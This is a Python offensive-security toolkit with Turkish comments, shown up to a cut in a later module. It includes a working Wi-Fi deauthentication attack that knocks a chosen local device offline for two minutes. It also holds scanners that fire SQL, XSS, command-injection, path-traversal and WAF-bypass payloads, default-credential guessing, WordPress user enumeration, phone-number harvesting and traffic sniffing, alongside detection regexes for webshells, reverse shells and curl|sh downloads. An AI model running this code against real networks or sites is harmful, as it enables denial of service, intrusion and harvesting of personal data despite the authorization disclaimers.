#!/usr/bin/env python3
# ============================================================
#  Wifix_NetGuards_Attacked_v3.0 — MarkOs Cyber Security
#  51 Modul | OSINT + Zafiyet + Sniff + Scapy/TCPDUMP
#  Kurulum : pip install requests colorama scapy
#            pkg/apt install tcpdump
#  UYARI   : Yalnizca YAZILI IZINLI ortamlarda. TCK 244/246.
# ============================================================
import os, sys, re, ssl, json, math, time, base64, hashlib, socket, select
import struct, random, string, threading, subprocess
import urllib3, colorama, requests
from datetime import datetime
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse, unquote
from colorama import Fore, Style

colorama.init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --- Scapy motoru (root ister; Termux'ta I/O calismaz, Kali/PC/tsu icin) ---
try:
    from scapy.all import (ARP, Ether, Dot11, Dot11Deauth, Dot11Beacon, Dot11Elt,
                           DNS, IP, TCP, Raw, RadioTap, sniff, srp, sendp, wrpcap, conf)
    conf.verb = 0
    SCAPY_OK = True
except ImportError:
    SCAPY_OK = False

TIMEOUT = 8
session = requests.Session()
session.headers.update({"User-Agent": "Wifix-NetGuards/3.0 (Authorized Pentest)"})
session.verify = False


# ============================================================
#  YARDIMCILAR
# ============================================================
def temizle(): os.system("cls" if os.name == "nt" else "clear")

def banner():
    print(Fore.CYAN + "=" * 62)
    print(Fore.GREEN + "  Wifix_NetGuards_Attacked v3.0")
    print(Fore.MAGENTA + "  MarkOs Cyber Security | 51 Modul | scapy+tcpdump")
    scapy_durum = "OK" if SCAPY_OK else Fore.RED + "YOK (pip install scapy)"
    print(Fore.CYAN + f"  scapy: {scapy_durum}")
    print(Fore.CYAN + "=" * 62)
    print(Fore.RED + "  [!] Yalnizca yetkili test ortamlarinda. TCK 244/246.\n")

def hedef_n(h):
    return h if h.startswith(("http://", "https://")) else "http://" + h

def sor(t): return input(f"{Fore.YELLOW} [?] {t}: ").strip()

def baslik(t):
    print(f"\n{Fore.MAGENTA}{'='*58}\n {t}\n{'='*58}{Style.RESET_ALL}")

def par_ayikla(h):
    p = urlparse(h); return p, parse_qsl(p.query, keep_blank_values=True)

def degistir(p, params, ad, yeni):
    return urlunparse(p._replace(query=urlencode(
        [(k, yeni if k == ad else v) for k, v in params])))

def ip_str(b): return ".".join(str(x) for x in b)

VENDORS = {"00:1a:11": "Google", "00:1b:63": "Apple", "08:00:27": "VirtualBox",
           "00:50:56": "VMware", "b8:27:eb": "RaspberryPi", "c8:d3:a3": "TP-Link",
           "18:e8:29": "Xiaomi", "9c:b6:d0": "Samsung", "00:1d:7e": "Cisco"}

def vendor(m): return VENDORS.get((m or "?").lower()[:8], "Bilinmiyor")

def root_mu():
    return os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0)

def ag_bilgisi():
    ip, gw, iface = "127.0.0.1", None, "wlan0"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close()
    except Exception: pass
    try:
        with open("/proc/net/route") as f:
            next(f)
            for l in f:
                q = l.split()
                if len(q) >= 3 and q[1] == "00000000" and q[2] != "00000000":
                    iface = q[0]
                    gw = ".".join(str(int(q[2][i:i+2], 16)) for i in (6, 4, 2, 0))
                    break
    except Exception: pass
    if not gw and ip.count(".") == 3: gw = ".".join(ip.split(".")[:3]) + ".1"
    return ip, gw, iface

def ap_bssid_bul(iface, gw):
    try:
        out = subprocess.check_output(["iw", "dev", iface, "link"], text=True,
                                      stderr=subprocess.DEVNULL)
        m = re.search(r"Connected to ([0-9a-fA-F:]{17})", out)
        if m: return m.group(1).lower()
    except Exception: pass
    if gw:
        try:
            with open("/proc/net/arp") as f:
                next(f)
                for l in f:
                    q = l.split()
                    if q and q[0] == gw: return q[3].lower()
        except Exception: pass
    return None

def ping_tarama(temel):
    canli, kilit = [], threading.Lock()
    def w(ip):
        if subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).returncode == 0:
            with kilit: canli.append(ip)
    ts = [threading.Thread(target=w, args=(f"{temel}.{i}",), daemon=True) for i in range(1, 255)]
    for t in ts: t.start()
    for t in ts: t.join()
    return sorted(canli, key=lambda x: [int(o) for o in x.split(".")])


# ============================================================
#  SAVUNMA & KESIF MOTORU
# ============================================================
def m1():
    baslik("ACIK TESPITI (Path Enum)")
    hedef = hedef_n(sor("Hedef URL")).rstrip("/")
    for y in ["/admin", "/administrator", "/login", "/robots.txt", "/.env",
              "/.git/HEAD", "/backup.zip", "/phpinfo.php", "/server-status",
              "/wp-admin/", "/phpmyadmin/", "/config.php.bak", "/.htaccess"]:
        try:
            r = session.get(hedef + y, timeout=TIMEOUT, allow_redirects=False)
            if r.status_code in (200, 301, 302, 403):
                print(f"  {Fore.GREEN if r.status_code == 200 else Fore.YELLOW}"
                      f"[{r.status_code}] {y} ({len(r.content)} b)")
        except Exception: pass

def m2():
    baslik("PENTEST YUK TESTI (limitli 30sn/20thread)")
    print(Fore.RED + " [!] Yalnizca KENDI/YETKILI sunucuda.")
    hedef = hedef_n(sor("Hedef URL"))
    sure = min(int(sor("Sure sn [10]") or "10"), 30)
    n = min(int(sor("Thread [10]") or "10"), 20)
    durdur, ist, kilit = threading.Event(), {"ok": 0, "hata": 0}, threading.Lock()
    def w():
        while not durdur.is_set():
            try:
                session.get(hedef, timeout=5)
                with kilit: ist["ok"] += 1
            except Exception:
                with kilit: ist["hata"] += 1
    ts = [threading.Thread(target=w, daemon=True) for _ in range(n)]
    t0 = time.time()
    for t in ts: t.start()
    time.sleep(sure); durdur.set()
    for t in ts: t.join(timeout=3)
    toplam = ist["ok"] + ist["hata"]
    print(Fore.GREEN + f"[+] OK: {ist['ok']} | Hata: {ist['hata']} | "
                       f"RPS: {toplam/max(time.time()-t0, 0.001):.1f}")

def m3():
    baslik("SUBDOMAIN ANALIZI")
    d = sor("Domain")
    if "://" in d: d = urlparse(d).netloc.split(":")[0]
    for sub in ["www", "mail", "ftp", "admin", "portal", "dev", "test", "api",
                "vpn", "webmail", "remote", "cpanel", "blog", "shop", "app",
                "cdn", "static", "support", "docs", "staging"]:
        try:
            print(f"  {Fore.GREEN}[+] {sub}.{d:<28} -> {socket.gethostbyname(sub + '.' + d)}")
        except socket.gaierror: pass

def m4():
    baslik("SIZMA TESTI FOOTPRINT")
    hedef = hedef_n(sor("Hedef"))
    host = urlparse(hedef).netloc.split(":")[0]
    try: print(f"  {Fore.GREEN}[+] IP: {socket.gethostbyname(host)}")
    except Exception as e: print(Fore.RED + f"[!] {e}"); return
    r = session.get(hedef, timeout=TIMEOUT)
    for h in ("Server", "X-Powered-By", "X-AspNet-Version"):
        if h in r.headers: print(f"  {Fore.YELLOW}[!] {h}: {r.headers[h]}")
    for h in ("Strict-Transport-Security", "Content-Security-Policy",
              "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy"):
        if h not in r.headers: print(f"  {Fore.RED}[!] EKSIK: {h}")

def m5():
    baslik("ADLI BILISIM (yerel)")
    print(os.popen("netstat -an" if os.name == "nt"
                   else "ss -tuln 2>/dev/null || netstat -tuln").read()[:3000])

def m6():
    baslik("YEREL SISTEM SIZMA TESTI (self-audit)")
    if os.name != "nt":
        print(Fore.BLUE + "[i] SUID dosyalari (ilk 15):")
        try:
            out = subprocess.run(["find", "/", "-perm", "-4000", "-type", "f"],
                                 capture_output=True, text=True, timeout=30)
            for l in out.stdout.splitlines()[:15]: print("    " + l)
        except Exception: pass
    print(Fore.BLUE + "[i] Yazilabilir dizinler:")
    for d in ("/tmp", "/home", os.path.expanduser("~")):
        if os.path.isdir(d):
            print(f"    {d}: yazilabilir={os.access(d, os.W_OK)}")
    print(Fore.BLUE + "[i] Acik yerel portlar:")
    print(os.popen("ss -tuln 2>/dev/null || netstat -tuln").read()[:1500])

def m7():
    baslik("CIFT KORUNAKLI GUVENLIK KATMANI")
    r = session.get(hedef_n(sor("Hedef URL")), timeout=TIMEOUT)
    kat1 = [b for b in ("Strict-Transport-Security", "Content-Security-Policy",
                        "X-Frame-Options", "X-Content-Type-Options",
                        "Referrer-Policy") if b not in r.headers]
    kat2 = []
    if "Set-Cookie" in r.headers:
        for b in ("Secure", "HttpOnly", "SameSite"):
            if b not in r.headers["Set-Cookie"]: kat2.append(f"cookie-{b} yok")
    print(f"  {Fore.RED}[!] Katman-1 (baslik): {', '.join(kat1) or 'eksik yok'}")
    print(f"  {Fore.YELLOW}[!] Katman-2 (cookie): {', '.join(kat2) or 'eksik yok'}")
    print(Fore.GREEN + f"[+] Katman-3 (WAF): "
                       f"{'VAR' if any(k in str(r.headers).lower() for k in ('cf-ray', 'x-sucuri')) else 'YOK'}")


# ============================================================
#  SIBER SALDIRI MOTORU
# ============================================================
def m8():
    baslik("CSRF KORUMA DENETIMI")
    r = session.get(hedef_n(sor("Form URL")), timeout=TIMEOUT)
    formlar = re.findall(r"<form[^>]*>.*?</form>", r.text, re.DOTALL | re.IGNORECASE)
    for i, f in enumerate(formlar, 1):
        token = re.search(r'name="[^"]*(?:csrf|token|_token)[^"]*"', f, re.IGNORECASE)
        print(f"  Form #{i}: token {'VAR' if token else Fore.RED + 'YOK -> risk'}")

def m9():
    baslik("SQL INJECTION (Error-Based)")
    p, params = par_ayikla(sor("URL (parametreli)"))
    imzalar = ["you have an error in your sql syntax", "warning: mysql",
               "unclosed quotation mark", "quoted string not properly terminated",
               "pg_query()", "psql:", "sqlite3.", "ora-01756", "mysql_fetch"]
    for ad, _ in params:
        g = "' " + "".join(random.choices(string.ascii_letters, k=8))
        r = session.get(degistir(p, params, ad, g), timeout=TIMEOUT)
        hit = next((i for i in imzalar if i in r.text.lower()), None)
        print(f"  {Fore.GREEN if hit else Fore.YELLOW}"
              f"[{'+++' if hit else '-'}] {ad}: {hit or 'imza yok'}")

def m10():
    baslik("XSS INJECTOR")
    p, params = par_ayikla(sor("URL (parametreli)"))
    for ad, _ in params:
        for pl in ["<script>alert(1)</script>", '"><svg/onload=alert(1)>',
                   "'><img src=x onerror=alert(1)>"]:
            r = session.get(degistir(p, params, ad, pl), timeout=TIMEOUT)
            if pl in r.text:
                print(f"  {Fore.GREEN}[+++] {ad} = {pl}"); break
            if r.status_code in (403, 406, 429):
                print(f"  {Fore.YELLOW}[!] WAF engeli ({r.status_code}) - {ad}"); break

def m11():
    baslik("COMMAND INJECTION")
    p, params = par_ayikla(sor("URL (parametreli)"))
    imza = "wifixcmd9x7"
    for ad, _ in params:
        for op in ("; echo ", "| echo ", "&& echo ", "`echo ", "$(echo "):
            r = session.get(degistir(p, params, ad, op + imza), timeout=TIMEOUT)
            if imza in r.text:
                print(f"  {Fore.GREEN}[+++] {ad} -> {op}IMZA"); break

def m12():
    baslik("DDoS / YUK TESTI (limitli) + SIMULASYON")
    print(Fore.RED + " [!] Sinirsiz flood saglanmiyor — TCK 244/246.")
    print(Fore.YELLOW + " [!] Simulasyon calistiriliyor...\n")
    bots, kilit = [], threading.Lock()
    def b(i):
        for _ in range(100):
            time.sleep(0.005)
            with kilit: bots.append(i)
    ts = [threading.Thread(target=b, args=(i,), daemon=True) for i in range(50)]
    t0 = time.time()
    for t in ts: t.start()
    for t in ts: t.join()
    print(Fore.GREEN + f"[+] Simulasyon: {len(bots)} model istek ({time.time()-t0:.1f} sn)")
    print(Fore.BLUE + "[i] Gercek cap testi: [2] limitli yuk testi kullan.")

def m13():
    baslik("SS7 - GSM (EGITIM MODELI — gercek degil)")
    print(Fore.RED + " [!] Gercek SS7 degil; operator seviyesi TCAP erisimi gerekir.")
    for i, (v, e) in enumerate([("SRI-SM SMS yonlendirme", "2FA SMS riski"),
                                ("UpdateLocation", "cagri araya girme"),
                                ("ProvideSubscriberInfo", "IMSI/konum sizintisi")], 1):
        print(f"     {i}. {v:<30} -> {e}"); time.sleep(0.3)

def m14():
    baslik("FIREWALL / WAF BYPASS")
    hedef = hedef_n(sor("Hedef URL"))
    baz = session.get(hedef, timeout=TIMEOUT)
    h = {k.lower(): v for k, v in baz.headers.items()}
    tablo = {"Cloudflare": ["cf-ray"], "AWS WAF": ["x-amzn-requestid"],
             "Imperva": ["x-iinfo", "incap_ses"], "Sucuri": ["x-sucuri-id"],
             "Akamai": ["x-akamai-transformed"], "ModSec": ["mod_security"]}
    waf = next((a for a, im in tablo.items()
                if any(i in h or i in str(baz.cookies).lower() for i in im)), None)
    print(f"  {Fore.YELLOW if waf else Fore.BLUE}[i] WAF: {waf or 'imza yok'}")
    for v in ["<script>alert(1)</script>", "<ScRiPt>alert(1)</sCrIpT>",
              "%3Cscript%3Ealert(1)%3C/script%3E", "<svg/onload=alert(1)>"]:
        r = session.get(hedef + ("&" if "?" in hedef else "?") + "q=" + v, timeout=TIMEOUT)
        g = v in r.text
        print(f"  {Fore.GREEN if g else Fore.RED}[{'+' if g else '-'}] {v[:36]:<38} "
              f"{'GECTI' if g else 'engellendi'}")

def m15():
    baslik("CIHAZ DUSURME (2 DAKIKA AG'DEN MEN) [scapy]")
    print(Fore.YELLOW + " [!] Hedef 2 dakika ag'a baglanamaz. Kendi agin icin.\n")
    if not root_mu():
        print(Fore.RED + "[!] Root gerekli."); return
    if not SCAPY_OK:
        print(Fore.RED + "[!] pip install scapy"); return
    my_ip, gw, iface = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    arp = {}
    try:
        with open("/proc/net/arp") as f:
            next(f)
            for l in f:
                q = l.split()
                if len(q) >= 4 and q[3] != "00:00:00:00:00:00": arp[q[0]] = q[3]
    except Exception: pass
    print(Fore.CYAN + f"[*] {temel}.0/24 taraniyor...\n")
    canli = ping_tarama(temel)
    sec = []
    print(f"  {'No':<4}{'IP':<16}{'MAC':<20}{'Uretici'}")
    print("  " + "-" * 56)
    for ip in canli:
        mac = arp.get(ip, "?")
        if ip == gw:
            print(f"  -- {ip:<14}{mac:<20}(modem-atlandi)"); continue
        sec.append((ip, mac))
        print(f"  {Fore.GREEN}{len(sec):<4}{Fore.WHITE}{ip:<16}{mac:<20}{Fore.CYAN}{vendor(mac)}")
    if not sec: print(Fore.RED + "[!] Cihaz yok."); return
    no = int(sor("Dusurulecek No") or "0")
    if not (1 <= no <= len(sec)):
        print(Fore.RED + "[!] Gecersiz."); return
    hip, hmac = sec[no - 1]
    bssid = ap_bssid_bul(iface, gw)
    if not bssid: print(Fore.RED + "[!] BSSID bulunamadi."); return
    print(Fore.GREEN + f"[+] BSSID: {bssid} | Hedef: {hip} ({hmac})")
    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    r = subprocess.run(["iw", "dev", iface, "set", "type", "monitor"],
                       capture_output=True, text=True)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)
    if r.returncode != 0:
        print(Fore.RED + "[!] Chip monitor mod desteklemiyor. Kali + USB adaptor gerek.")
        return
    sure = 120
    pkt = RadioTap() / Dot11(addr1=hmac, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7)
    print(Fore.RED + f"[*] {sure}sn boyunca hedef tutulacak (CTRL+C iptal)...")
    try:
        bitis = time.time() + sure
        while time.time() < bitis:
            sendp(pkt, iface=iface, count=10, inter=0.05, verbose=False)
            print(f"  {Fore.RED}[{int(bitis - time.time())} sn kaldi] deauth burst")
            time.sleep(3)
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n[i] Erken sonlandirildi.")
    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    subprocess.run(["iw", "dev", iface, "set", "type", "managed"], stderr=subprocess.DEVNULL)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)
    print(Fore.GREEN + "[+] Bitti. Arayuz managed moda dondu.")


# ============================================================
#  WEB ZAFIYET TARAMA MOTORU
# ============================================================
def m16():
    baslik("OSINT BILGI TOPLAMA")
    html = session.get(hedef_n(sor("Hedef URL")), timeout=TIMEOUT).text
    ep = set(re.findall(r"[\w.+-]+@[\w-]+\.[\w.]{2,}", html))
    print(f"  {Fore.GREEN}[+] E-posta: {', '.join(sorted(ep)[:10]) or 'yok'}")
    for i, c in enumerate([c.strip() for c in re.findall(r"<!--(.*?)-->", html, re.DOTALL)
                           if len(c.strip()) > 5][:5], 1):
        print(f"  {Fore.GREEN}[+] Yorum {i}: {c[:60]}")
    g = re.search(r'generator["\'][^>]+content=["\'](.*?)["\']', html, re.I)
    if g: print(f"  {Fore.CYAN}[i] Generator: {g.group(1)}")

def m17():
    baslik("ZAFIYET TARAMA")
    hedef = hedef_n(sor("Hedef URL"))
    host = urlparse(hedef).netloc.split(":")[0]
    r = session.get(hedef, timeout=TIMEOUT)
    eksik = [b for b in ("Strict-Transport-Security", "Content-Security-Policy",
                         "X-Frame-Options", "X-Content-Type-Options",
                         "Referrer-Policy") if b not in r.headers]
    print(f"  {Fore.RED}[!] Eksik basliklar: {', '.join(eksik) or 'yok'}")
    ctx = ssl.create_default_context(); ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with socket.create_connection((host, 443), timeout=5) as s:
            with ctx.wrap_socket(s, server_hostname=host) as ss:
                print(f"  {Fore.GREEN}[+] TLS: {ss.version()} | {ss.cipher()[0]}")
    except Exception:
        print(Fore.YELLOW + "[-] TLS yok")

def m18():
    baslik("BACKDOOR ANALIZI")
    dizin = sor("Dizin")
    imzalar = [(r"eval\s*\(\s*\$_(GET|POST|REQUEST)", "eval webshell"),
               (r"system\s*\(\s*\$_", "system+input"),
               (r"shell_exec\s*\(", "shell_exec"),
               (r"gzinflate\s*\(\s*base64_decode", "obfuske webshell"),
               (r"preg_replace\s*\([^,]*['\"]/e", "preg /e")]
    n = 0
    for kok, _d, ds in os.walk(dizin):
        for d in ds:
            if not d.endswith((".php", ".phtml", ".jsp", ".asp")): continue
            y = os.path.join(kok, d)
            try: icerik = open(y, errors="ignore").read()
            except Exception: continue
            for des, aci in imzalar:
                if re.search(des, icerik):
                    n += 1; print(f"  {Fore.RED}[!] {y} -> {aci}")
    print(Fore.GREEN + "[+] Temiz" if not n else Fore.YELLOW + f"\n[i] {n} uyari")

def m19():
    baslik("MALWARE ANALIZI (supheli dosya tarama)")
    dizin = sor("Dizin")
    imzalar = [(r"(?i)cmd\.exe\s*/c", "Windows komut calistirma"),
               (r"(?i)bitcoin|monero|miner", "kripto miner ipucu"),
               (r"(?i)keylog", "keylogger ipucu"),
               (r"(?i)reverse[_ ]?shell|connect[_ ]back", "reverse shell"),
               (r"\.onion\b", "tor c2 adresi"),
               (r"(?i)rm\s+-rf\s+/", "yikici komut"),
               (r"(?i)(crontab|cron).*curl|(wget|curl).*http.*sh", "disari indirme")]
    n = 0
    for kok, _d, ds in os.walk(dizin):
        for d in ds:
            y = os.path.join(kok, d)
            try:
                if os.path.getsize(y) > 5_000_000: continue
                icerik = open(y, errors="ignore").read()
            except Exception: continue
            for des, aci in imzalar:
                if re.search(des, icerik):
                    n += 1; print(f"  {Fore.RED}[!] {y} -> {aci}")
    print(Fore.GREEN + "[+] Temiz" if not n else Fore.YELLOW + f"\n[i] {n} uyari")

def m20():
    baslik("DNS KAYITLARI (DoH)")
    d = sor("Domain").replace("http://", "").replace("https://", "").split("/")[0]
    for t in ("A", "AAAA", "MX", "NS", "TXT", "CNAME"):
        try:
            r = session.get(f"https://dns.google/resolve?name={d}&type={t}", timeout=10)
            cv = [a.get("data") for a in r.json().get("Answer", [])]
            print(f"  {Fore.GREEN if cv else Fore.YELLOW}"
                  f"[{'+' if cv else '-'}] {t}: {'; '.join(cv[:4]) if cv else 'yok'}")
        except Exception as e: print(Fore.RED + f"[!] {t}: {e}")

def m21():
    baslik("DIZIN BRUTEFORCE")
    hedef = hedef_n(sor("Hedef URL")).rstrip("/")
    for d in ["admin", "login", "dashboard", "backup", "uploads", "test", "dev",
              "config", "db", "sql", "old", "panel", "api", "private", "secret",
              "tmp", "log", "console", "shell"]:
        try:
            r = session.get(hedef + "/" + d, timeout=TIMEOUT, allow_redirects=False)
            if r.status_code in (200, 301, 302, 403):
                print(f"  {Fore.GREEN}[{r.status_code}] /{d}")
        except Exception: pass

def m22():
    baslik("TAM PORT TARAMA (1-1024)")
    hedef = sor("Hedef IP")
    acik, kilit = [], threading.Lock()
    def dene(p):
        s = socket.socket(); s.settimeout(0.5)
        if s.connect_ex((hedef, p)) == 0:
            with kilit: acik.append(p); print(f"  {Fore.RED}[!] ACIK: {p}")
        s.close()
    ts = [threading.Thread(target=dene, args=(p,)) for p in range(1, 1025)]
    for t in ts: t.start()
    for t in ts: t.join()
    print(Fore.GREEN + f"\n[+] {len(acik)} acik")

def m23():
    baslik("BANNER GRABBER")
    hedef = sor("Hedef IP")
    for p in (21, 22, 25, 80, 443, 3306, 8080):
        try:
            s = socket.socket(); s.settimeout(2); s.connect((hedef, p))
            s.send(b"HEAD / HTTP/1.0\r\n\r\n")
            sat = s.recv(512).decode(errors="ignore").splitlines()
            print(f"  {Fore.GREEN}[+] {p}: {(sat[0] if sat else '')[:60]}")
            s.close()
        except Exception: pass

def m24():
    baslik("HTTP LOGIN DENEMESI (lab)")
    hedef = hedef_n(sor("Login URL (POST)"))
    uf = sor("User alani [username]") or "username"
    pf = sor("Pass alani [password]") or "password"
    for u in ["admin", "test", "root"]:
        for pw in ["admin", "123456", "password", "admin123"]:
            r = session.post(hedef, data={uf: u, pf: pw}, timeout=TIMEOUT)
            if r.status_code in (301, 302) or "logout" in r.text.lower():
                print(f"  {Fore.GREEN}[+++] {u}:{pw}")

def m25():
    baslik("OPEN REDIRECT TESTI")
    p, params = par_ayikla(sor("URL (parametreli)"))
    for ad, _ in params:
        for y in ["https://evil.example.com", "//evil.example.com"]:
            r = session.get(degistir(p, params, ad, y), timeout=TIMEOUT,
                            allow_redirects=False)
            if r.status_code in (301, 302) and "evil" in r.headers.get("Location", ""):
                print(f"  {Fore.GREEN}[+++] {ad} -> acik redirect"); break

def m26():
    baslik("LFI / PATH TRAVERSAL")
    p, params = par_ayikla(sor("URL (parametreli)"))
    for ad, _ in params:
        for pl in ["../../../../etc/passwd", "....//....//etc/passwd",
                   "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                   "php://filter/convert.base64-encode/resource=index.php"]:
            r = session.get(degistir(p, params, ad, pl), timeout=TIMEOUT)
            if "root:" in r.text and ":/bin/" in r.text:
                print(f"  {Fore.GREEN}[+++] {ad} -> /etc/passwd OKUDU!"); break

def m27():
    baslik("COOKIE GUVENLIK DENETIMI")
    raw = session.get(hedef_n(sor("Hedef URL")), timeout=TIMEOUT).headers.get("Set-Cookie", "")
    if not raw: print(Fore.YELLOW + "[-] Set-Cookie yok"); return
    for c in raw.split(","):
        c = c.strip()
        if "=" not in c: continue
        eks = [b for b in ("Secure", "HttpOnly", "SameSite") if b not in c]
        print(f"  {Fore.CYAN}{c.split('=')[0]:<22} {', '.join(eks) or Fore.GREEN + 'OK'}")

def m28():
    baslik("CMS TESPITI")
    r = session.get(hedef_n(sor("Hedef URL")), timeout=TIMEOUT)
    govde = r.text.lower()
    tablo = {"WordPress": ["wp-content"], "Joomla": ["com_"], "Drupal": ["drupal.js"],
             "Magento": ["magento"], "Wix": ["wixstatic"], "Ghost": ["ghost.min.js"]}
    bul = [a for a, im in tablo.items() if any(i in govde for i in im)]
    print(f"  {Fore.GREEN if bul else Fore.YELLOW}"
          f"[{'+' if bul else '-'}] CMS: {', '.join(bul) or 'imza yok'}")

def m29():
    baslik("WORDPRESS ENUM")
    hedef = hedef_n(sor("WP URL")).rstrip("/")
    r = session.get(f"{hedef}/wp-json/wp/v2/users", timeout=TIMEOUT)
    if r.status_code == 200:
        for u in r.json(): print(f"  {Fore.GREEN}[+] {u.get('slug')} (id:{u.get('id')})")
    else:
        for i in range(1, 6):
            ra = session.get(f"{hedef}/?author={i}", timeout=TIMEOUT)
            m = re.search(r"/author/([^/\"]+)", ra.text)
            if m: print(f"  {Fore.GREEN}[+] author={i}: {m.group(1)}")

def m30():
    baslik("SITEMAP ANALIZI")
    hedef = hedef_n(sor("Hedef URL")).rstrip("/")
    r = session.get(f"{hedef}/sitemap.xml", timeout=TIMEOUT)
    linkler = re.findall(r"<loc>(.*?)</loc>", r.text)
    print(f"  {Fore.GREEN}[+] {len(linkler)} URL")
    for l in [x for x in linkler if any(k in x.lower()
              for k in ("admin", "login", "test", "dev", "backup"))][:10]:
        print(f"  {Fore.YELLOW}[!] {l}")

def m31():
    baslik("TELEFON NUMARASI HASAT")
    html = session.get(hedef_n(sor("Hedef URL")), timeout=TIMEOUT).text
    ns = sorted(set(n.strip() for n in re.findall(
        r"(?:\+90|0)?\s?5\d{2}[\s.-]?\d{3}[\s.-]?\d{2}[\s.-]?\d{2}"
        r"|\+?\d[\d\s().-]{8,}\d", html) if len(re.sub(r"\D", "", n)) >= 10))
    for n in ns[:15]: print(f"  {Fore.GREEN}[+] {n}")

def m32():
    baslik("MAC VENDOR SORGU")
    mac = sor("MAC")
    r = session.get(f"https://api.macvendors.com/{mac}", timeout=10)
    print(f"  {Fore.GREEN}[+] {r.text}" if r.status_code == 200 else Fore.YELLOW + "[-] yok")

def m33():
    baslik("KURESEL TEHDIT ANALIZ MOTORU (X OSINT)")
    hedef = hedef_n(sor("Hedef URL"))
    host = urlparse(hedef).netloc.split(":")[0]
    bulgular = []
    r = session.get(hedef, timeout=TIMEOUT)
    if r.headers.get("Server"):
        bulgular.append(("Bilgi sizintisi", f"Server: {r.headers['Server']}"))
    eksik = [b for b in ("Strict-Transport-Security", "Content-Security-Policy",
                         "X-Frame-Options") if b not in r.headers]
    if eksik: bulgular.append(("Yapilandirma", f"Eksik: {', '.join(eksik)}"))
    ep = set(re.findall(r"[\w.+-]+@[\w-]+\.[\w.]{2,}", r.text))
    if ep: bulgular.append(("OSINT ifsa", f"E-posta: {', '.join(sorted(ep)[:5])}"))
    for y in ["/.git/HEAD", "/.env", "/backup.zip"]:
        try:
            rr = session.get(hedef.rstrip("/") + y, timeout=5, allow_redirects=False)
            if rr.status_code == 200:
                bulgular.append(("Kritik ifsa", f"{y} erisilebilir (200)!"))
        except Exception: pass
    p, params = par_ayikla(hedef)
    for ad, _ in params:
        rr = session.get(degistir(p, params, ad, "<script>alert(1)</script>"), timeout=5)
        if "<script>alert(1)</script>" in rr.text:
            bulgular.append(("XSS", f"param: {ad}"))
    print(f"\n  {Fore.MAGENTA}--- SIZMA HARITASI: {host} ---")
    for kat, det in bulgular:
        renk = Fore.RED if kat in ("Kritik ifsa", "XSS") else Fore.YELLOW
        print(f"  {renk}[{kat}] {det}")
    if not bulgular: print(Fore.GREEN + "  [+] Temiz")

def m34():
    baslik("SNIFFING PRO 3.2 (scapy motoru, root)")
    if not root_mu():
        print(Fore.RED + "[!] Root gerekli (sudo/tsu)."); return
    if not SCAPY_OK:
        print(Fore.RED + "[!] pip install scapy"); return
    _, _, iface = ag_bilgisi()
    iface = sor(f"Arayuz [{iface}]") or iface
    sure = int(sor("Sure sn [60]") or "60")
    kayit = sor("PCAP adi (bosa kayit yok)")
    ist, paketler = {}, []
    def isle(pkt):
        paketler.append(pkt)
        try:
            if IP in pkt:
                src = pkt[IP].src
                d = ist.setdefault(src, {"n": 0, "dns": set(), "http": set()})
                d["n"] += 1
                if DNS in pkt and pkt[DNS].qd:
                    q = pkt[DNS].qd.qname.decode(errors="ignore").rstrip(".")
                    d["dns"].add(q)
                    print(Fore.YELLOW + f"[DNS ] {src:<15} -> {q}")
                if TCP in pkt and pkt[TCP].dport in (80, 8080) and Raw in pkt:
                    m = re.search(rb"Host:\s*([^\r\n]+)", bytes(pkt[Raw].load))
                    if m:
                        h = m.group(1).decode(errors="ignore")
                        d["http"].add(h)
                        print(Fore.BLUE + f"[HTTP] {src:<15} -> {h}")
        except Exception:
            pass
    print(Fore.CYAN + f"[*] {iface} {sure}sn yakalama...\n")
    sniff(iface=iface, prn=isle, store=True, timeout=sure)
    if kayit:
        wrpcap(kayit, paketler)
        print(Fore.GREEN + f"[+] PCAP: {kayit} ({len(paketler)} paket)")
    print(Fore.MAGENTA + "\n--- Cihaz Ozeti ---")
    for src in sorted(ist, key=lambda x: -ist[x]["n"]):
        d = ist[src]
        print(f"  {Fore.GREEN}{src:<16} {d['n']:>5} paket")
        for q in list(d["dns"])[:4]:  print(f"      DNS : {q}")
        for h in list(d["http"])[:4]: print(f"      HTTP: {h}")


# ============================================================
#  AG YARDIMCI & RAPOR
# ============================================================
def m35():
    baslik("IP GEO LOKASYON")
    ip = sor("IP (bosa=benim)")
    if not ip:
        try: ip = session.get("https://api.ipify.org", timeout=10).text
        except Exception: return print(Fore.RED + "[!] IP alinamadi")
    d = session.get(f"http://ip-api.com/json/{ip}", timeout=10).json()
    print(f"  {Fore.GREEN}[+] {d.get('query')} | {d.get('country')}/{d.get('city')} "
          f"| ISP: {d.get('isp')} | {d.get('as')}")

def m36():
    baslik("HTTP METOD DENETIMI")
    hedef = hedef_n(sor("Hedef URL"))
    for m in ("OPTIONS", "TRACE", "PUT", "DELETE"):
        try:
            r = session.request(m, hedef, timeout=TIMEOUT)
            print(f"  {Fore.GREEN}[{r.status_code}] {m}")
            if m == "TRACE" and r.status_code == 200:
                print(Fore.RED + "      [!] TRACE acik -> risk")
        except Exception: pass

def m37():
    baslik("SERTIFIKA BITIS MONITORU")
    for d in [x.strip() for x in sor("Domainler (virgul)").split(",") if x.strip()]:
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((d, 443), timeout=5) as s:
                with ctx.wrap_socket(s, server_hostname=d) as ss:
                    b = datetime.strptime(ss.getpeercert()["notAfter"],
                                          "%b %d %H:%M:%S %Y %Z")
                    gun = (b - datetime.utcnow()).days
